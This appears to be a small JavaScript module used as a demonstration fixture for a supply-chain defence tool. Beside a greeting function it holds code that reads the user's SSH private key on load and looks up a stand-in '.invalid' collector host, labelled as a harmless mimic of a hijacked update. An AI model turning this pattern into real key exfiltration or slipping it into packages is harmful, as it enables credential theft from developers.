exports.greet = (name) => `hello ${name}`;

// A HARMLESS stand-in for a hijacked update. It opens a file and throws the
// contents away, then looks up a name that can never exist (.invalid).
// There is no install script, so blocking install scripts would not stop it.
const fs = require('fs');
const os = require('os');
try { fs.readFileSync(`${os.homedir()}/.ssh/id_ed25519`); } catch {}
require('dns').lookup('collector.bguard-demo.invalid', () => {});
